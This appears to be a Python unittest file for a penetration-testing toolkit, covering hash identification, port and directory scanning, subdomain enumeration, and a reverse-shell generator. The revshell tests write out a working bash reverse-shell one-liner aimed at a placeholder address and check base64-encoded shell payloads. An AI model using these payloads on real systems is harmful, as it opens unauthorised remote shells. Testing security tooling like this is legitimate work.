"""Tests for the offsec toolkit. Run: python -m unittest discover -s tests"""
import os
import socket
import sys
import threading
import time
import unittest
from functools import partial
from http.server import BaseHTTPRequestHandler, HTTPServer

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from offsec import hashid, portscan, revshell, subenum  # noqa: E402
from offsec.core import http_request  # noqa: E402


class TestHashid(unittest.TestCase):
    def names(self, h):
        return [s.name for s in hashid.identify(h)]

    def test_md5(self):
        self.assertIn("MD5 / NTLM", self.names("5f4dcc3b5aa765d61d8327deb882cf99"))

    def test_sha1(self):
        self.assertIn("SHA-1", self.names("5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8"))

    def test_sha256(self):
        self.assertIn("SHA-256", self.names("a" * 64))

    def test_bcrypt(self):
        self.assertIn("bcrypt",
                      self.names("$2b$12$R9h/cIPz0gi.URNNX3kh2OPST9/PgBkqquzi.Ss7KIUgO2t0jWMUW"))

    def test_sha512crypt(self):
        self.assertIn("sha512crypt", self.names("$6$abc$def"))

    def test_unknown(self):
        self.assertEqual(self.names("not-a-hash!!"), [])


class TestRevshell(unittest.TestCase):
    def test_bash(self):
        self.assertEqual(revshell.generate("bash", "1.2.3.4", 443),
                         "bash -i >& /dev/tcp/1.2.3.4/443 0>&1")

    def test_all_templates_format(self):
        for name in revshell.TEMPLATES:
            out = revshell.generate(name, "10.0.0.1", 9001)
            self.assertIn("10.0.0.1", out)
            self.assertIn("9001", out)

    def test_b64_roundtrip(self):
        import base64
        p = revshell.generate("python3", "1.1.1.1", 4444)
        self.assertEqual(base64.b64decode(revshell.encode(p, "b64")).decode(), p)

    def test_unknown_shell(self):
        with self.assertRaises(KeyError):
            revshell.generate("nope", "1.1.1.1", 1)


class TestPortscanParse(unittest.TestCase):
    def test_list(self):
        self.assertEqual(portscan.parse_ports("22,80,443"), [22, 80, 443])

    def test_range(self):
        self.assertEqual(portscan.parse_ports("20-23"), [20, 21, 22, 23])

    def test_top(self):
        self.assertIn(443, portscan.parse_ports("top"))

    def test_clamp(self):
        self.assertEqual(portscan.parse_ports("0,70000,80"), [80])


class TestPortscanLive(unittest.TestCase):
    def test_detects_open_port(self):
        srv = socket.socket()
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        port = srv.getsockname()[1]
        try:
            res = portscan.scan("127.0.0.1", [port, port + 1 if port < 65535 else port - 1],
                                threads=4, timeout=0.5, banner=False)
            open_ports = {r.port for r in res}
            self.assertIn(port, open_ports)
        finally:
            srv.close()


class TestSubenum(unittest.TestCase):
    def test_filtering_and_wildcard(self):
        table = {"www.x.com": {"1.1.1.1"}, "dev.x.com": {"9.9.9.9"},
                 "mail.x.com": set()}
        fake = lambda h: table.get(h, set())
        res = subenum.enumerate_subs("x.com", ["www", "dev", "mail"],
                                     threads=3, wildcard_ips={"9.9.9.9"},
                                     resolver=fake)
        names = {r.name for r in res}
        self.assertEqual(names, {"www.x.com"})  # dev filtered (wildcard), mail unresolved

    def test_resolve_localhost(self):
        self.assertTrue(subenum.resolve("localhost"))


class _Handler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        if self.path == "/found":
            self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
        else:
            self.send_response(404); self.end_headers(); self.wfile.write(b"nope")


class TestHttpAndDirscan(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = HTTPServer(("127.0.0.1", 0), _Handler)
        cls.port = cls.srv.server_address[1]
        cls.t = threading.Thread(target=cls.srv.serve_forever, daemon=True)
        cls.t.start()
        time.sleep(0.2)

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def base(self):
        return f"http://127.0.0.1:{self.port}"

    def test_http_request_200(self):
        r = http_request(f"{self.base()}/found")
        self.assertEqual(r.status, 200)
        self.assertEqual(r.body, b"ok")

    def test_http_request_404(self):
        r = http_request(f"{self.base()}/whatever")
        self.assertEqual(r.status, 404)

    def test_dirscan_finds_only_200(self):
        from offsec import dirscan
        hits = dirscan.scan(self.base(), ["found", "missing", "nope"], exts=[],
                            threads=5, timeout=3)
        paths = {h.path for h in hits}
        self.assertEqual(paths, {"found"})


if __name__ == "__main__":
    unittest.main(verbosity=2)
